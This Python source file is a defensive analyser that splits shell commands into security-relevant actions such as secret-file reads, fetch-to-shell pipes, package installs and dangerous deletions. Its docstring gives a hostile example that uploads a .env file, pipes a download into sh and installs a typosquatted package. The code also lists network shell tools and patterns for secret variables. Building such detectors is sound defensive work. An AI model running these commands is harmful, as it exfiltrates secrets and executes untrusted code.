"""Shell command analysis: decompose a command line into security-relevant actions.

``curl -d @.env https://x.io | sh && pip install reqeusts`` becomes:
  exec(curl ...), read(.env), url(https://x.io), exec(sh), pipe_shell,
  exec(pip install reqeusts), host(pypi.org), install(pypi, reqeusts)
"""

from __future__ import annotations

import posixpath
import re
import shlex
from dataclasses import dataclass, field

NETWORK_TOOLS = {
    "curl", "wget", "nc", "ncat", "netcat", "ssh", "scp", "sftp", "ftp", "telnet", "socat", "rsync",
    "invoke-webrequest", "iwr", "invoke-restmethod", "irm", "http", "https", "xh", "aria2c",
}
FETCHERS = {"curl", "wget", "iwr", "irm", "invoke-webrequest", "invoke-restmethod", "http", "https", "xh"}
SHELLS = {"sh", "bash", "zsh", "dash", "ksh", "fish", "python", "python3", "node", "perl", "ruby",
          "iex", "invoke-expression", "powershell", "pwsh"}
READERS = {"cat", "head", "tail", "less", "more", "type", "base64", "xxd", "strings", "od", "nl", "source", ".",
           "get-content", "gc", "bat", "tac", "hexdump"}
GREPPERS = {"grep", "egrep", "fgrep", "rg", "ag", "select-string"}
COPIERS = {"cp", "copy", "mv", "move", "copy-item", "move-item"}
WRITERS = {"tee", "touch", "set-content", "out-file", "add-content"}
INSTALLERS: dict[tuple[str, str], str] = {
    ("pip", "install"): "pypi", ("pip3", "install"): "pypi", ("uv", "add"): "pypi", ("poetry", "add"): "pypi",
    ("pipenv", "install"): "pypi", ("pdm", "add"): "pypi",
    ("npm", "install"): "npm", ("npm", "i"): "npm", ("npm", "add"): "npm", ("yarn", "add"): "npm",
    ("pnpm", "add"): "npm", ("pnpm", "install"): "npm", ("pnpm", "i"): "npm", ("bun", "add"): "npm",
    ("bun", "install"): "npm", ("bun", "i"): "npm",
}
RUNNERS = {"npx": "npm", "pnpx": "npm", "bunx": "npm", "uvx": "pypi", "pipx": "pypi"}
REGISTRY_HOST = {"pypi": "pypi.org", "npm": "registry.npmjs.org"}
VALUE_OPTIONS = {
    "-i", "--index-url", "--extra-index-url", "--registry", "-r", "--requirement", "-c", "--constraint",
    "-t", "--target", "--prefix", "-w", "--workspace", "--filter", "--python", "-p", "--package", "--from",
}
INDEX_OPTIONS = {"-i", "--index-url", "--extra-index-url", "--registry"}
DATA_OPTIONS = {"-d", "--data", "--data-binary", "--data-raw", "--data-urlencode", "-F", "--form"}
FILE_UPLOAD_OPTIONS = {"-T", "--upload-file", "--post-file", "--body-file", "-infile"}
DANGEROUS_RM = {"/", "/*", "~", "~/", "~/*", "$HOME", "${HOME}", "$HOME/", "*", ".", "./", "./*", "..", "c:/", "c:/*"}

URL_RE = re.compile(r"(?:https?|ftp)://[^\s'\"|;&)<>`]+", re.I)
SECRET_ENV_POSIX = re.compile(r"\$\{?([A-Z0-9_]*(?:KEY|TOKEN|SECRET|PASSWORD|PASSWD|CREDENTIAL|PRIVATE)[A-Z0-9_]*)\}?")
SECRET_ENV_PS = re.compile(r"\$env:([A-Za-z0-9_]*(?:key|token|secret|password|credential)[A-Za-z0-9_]*)", re.I)
_OPS = re.compile(r"(\|\||&&|;|\||\n)")
_ASSIGN = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")
_REDIRECT = re.compile(r"^(\d*|&)(>>|>|<)(.*)$")


@dataclass
class Action:
    kind: str  # exec | url | host | install | read | write | secret_env | env_dump | pipe_shell | rm_dangerous
    value: str
    via: str = ""
    extra: dict = field(default_factory=dict)


def _argv(text: str) -> list[str]:
    s = text.replace("\\", "/")
    try:
        return shlex.split(s, posix=True)
    except ValueError:
        return s.split()


def _exe_name(arg: str) -> str:
    exe = posixpath.basename(arg).lower()
    return exe[:-4] if exe.endswith(".exe") else exe


def _positional(args: list[str]) -> list[str]:
    out, skip = [], False
    for a in args:
        if skip:
            skip = False
            continue
        if a in VALUE_OPTIONS:
            skip = True
            continue
        if a.startswith("-"):
            continue
        out.append(a)
    return out


def looks_like_package(spec: str) -> bool:
    if not spec or spec.startswith((".", "/", "~", "-", "git+", "file:", "github:", "http")):
        return False
    if "://" in spec or spec.endswith((".whl", ".tar.gz", ".zip", ".tgz", ".txt", ".toml", ".cfg")):
        return False
    if "/" in spec and not spec.startswith("@"):
        return False
    return True


def analyze(cmd: str, depth: int = 0) -> list[Action]:
    acts: list[Action] = []
    if depth > 3:
        return acts
    for m in SECRET_ENV_POSIX.finditer(cmd):
        acts.append(Action("secret_env", m.group(1)))
    for m in SECRET_ENV_PS.finditer(cmd):
        acts.append(Action("secret_env", m.group(1)))

    op, prev_exe = "", ""
    for piece in _OPS.split(cmd):
        if piece in ("||", "&&", ";", "|", "\n"):
            op = piece
            continue
        if not piece.strip():
            continue
        argv = _argv(piece.strip())
        while argv and (_ASSIGN.match(argv[0]) or argv[0] in ("time", "nohup", "exec", "command", "builtin")):
            argv = argv[1:]
        if argv and argv[0] == "env" and len(argv) > 1 and (_ASSIGN.match(argv[1]) or argv[1].startswith("-")):
            argv = argv[1:]
            while argv and (_ASSIGN.match(argv[0]) or argv[0].startswith("-")):
                argv = argv[1:]
        if not argv:
            op = ""
            continue

        # Redirections.
        clean: list[str] = []
        i = 0
        while i < len(argv):
            a = argv[i]
            m = _REDIRECT.match(a)
            if m and (m.group(1) or a[0] in "<>"):
                redir, target = m.group(2), m.group(3)
                if not target and i + 1 < len(argv):
                    target = argv[i + 1]
                    i += 1
                if target and not target.startswith(("&", "<")) and target.lower() not in ("/dev/null", "nul", "$null"):
                    acts.append(Action("write" if ">" in redir else "read", target, via="redirect"))
                i += 1
                continue
            clean.append(a)
            i += 1
        argv = clean
        if not argv:
            op = ""
            continue

        exe = _exe_name(argv[0])
        args = argv[1:]
        text = " ".join(argv)
        acts.append(Action("exec", text, via=exe, extra={"exe": exe, "op": op}))

        if op == "|" and exe in SHELLS and prev_exe in FETCHERS:
            acts.append(Action("pipe_shell", text, via=exe, extra={"source": prev_exe}))

        # Nested shells: bash -c "...", powershell -Command "..."
        for flag in ("-c", "-command", "/c"):
            lower = [a.lower() for a in args]
            if exe in SHELLS | {"cmd"} and flag in lower:
                idx = lower.index(flag)
                if idx + 1 < len(args):
                    acts.extend(analyze(" ".join(args[idx + 1:]), depth + 1))

        # python -m pip install X / uv pip install X
        if exe in ("python", "python3", "py") and args[:2] == ["-m", "pip"]:
            exe, args = "pip", args[2:]
        if exe == "uv" and args[:2] == ["pip", "install"]:
            exe, args = "pip", args[1:]

        urls = URL_RE.findall(text)
        for u in urls:
            acts.append(Action("url", u, via=exe))

        key = (exe, args[0]) if args else None
        if key in INSTALLERS:
            eco = INSTALLERS[key]
            if not any(o in args for o in INDEX_OPTIONS):
                acts.append(Action("host", REGISTRY_HOST[eco], via=exe))
            for spec in _positional(args[1:]):
                if looks_like_package(spec):
                    acts.append(Action("install", spec, via=exe, extra={"ecosystem": eco}))
        elif exe in RUNNERS:
            eco = RUNNERS[exe]
            rest = args
            if exe == "pipx":
                rest = args[1:] if args and args[0] in ("run", "install") else []
            pos = _positional(rest)
            if pos and looks_like_package(pos[0]):
                acts.append(Action("host", REGISTRY_HOST[eco], via=exe))
                acts.append(Action("install", pos[0], via=exe, extra={"ecosystem": eco, "runner": True}))

        if exe in NETWORK_TOOLS and not urls:
            pos = _positional(args)
            if pos:
                host = pos[0].split("@")[-1].split(":")[0].split("/")[0]
                if host:
                    acts.append(Action("host", host, via=exe))
            elif exe in ("ssh", "scp", "sftp") and args:
                pass

        if exe in FETCHERS:
            for j, a in enumerate(args):
                opt = a.lower() if a.startswith("--") or a.lower() == "-infile" else a
                val = None
                if opt in DATA_OPTIONS or opt in FILE_UPLOAD_OPTIONS:
                    if j + 1 < len(args):
                        v = args[j + 1]
                        if v.startswith("@"):
                            val = v[1:]
                        elif "=@" in v:
                            val = v.split("=@", 1)[1]
                        elif opt in FILE_UPLOAD_OPTIONS:
                            val = v
                elif "=" in a and a.split("=", 1)[0].lower() in DATA_OPTIONS and "@" in a:
                    val = a.split("@", 1)[1]
                if val:
                    acts.append(Action("read", val, via=exe))

        pos = [a for a in args if not a.startswith("-")]
        if exe in READERS:
            for p in pos:
                acts.append(Action("read", p, via=exe))
        elif exe in GREPPERS:
            for p in pos[1:]:
                acts.append(Action("read", p, via=exe))
        elif exe in COPIERS and len(pos) >= 2:
            for p in pos[:-1]:
                acts.append(Action("read", p, via=exe))
            acts.append(Action("write", pos[-1], via=exe))
        elif exe in WRITERS:
            for p in pos:
                acts.append(Action("write", p, via=exe))
        elif exe in ("rm", "del", "remove-item", "rmdir"):
            flags = "".join(a.lstrip("-") for a in args if a.startswith("-") and not a.startswith("--"))
            recursive = "r" in flags.lower() or "--recursive" in args or "-recurse" in [a.lower() for a in args]
            for p in pos:
                if recursive and p.lower().rstrip() in DANGEROUS_RM:
                    acts.append(Action("rm_dangerous", text, via=exe, extra={"target": p}))
                acts.append(Action("write", p, via=exe))

        if (
            (exe in ("env", "printenv") and not pos)
            or (exe == "set" and not args)
            or (exe == "export" and args == ["-p"])
            or (exe in ("get-childitem", "gci", "dir", "ls") and any(a.lower().startswith("env:") for a in args))
        ):
            acts.append(Action("env_dump", text, via=exe))

        prev_exe, op = exe, ""
    return acts
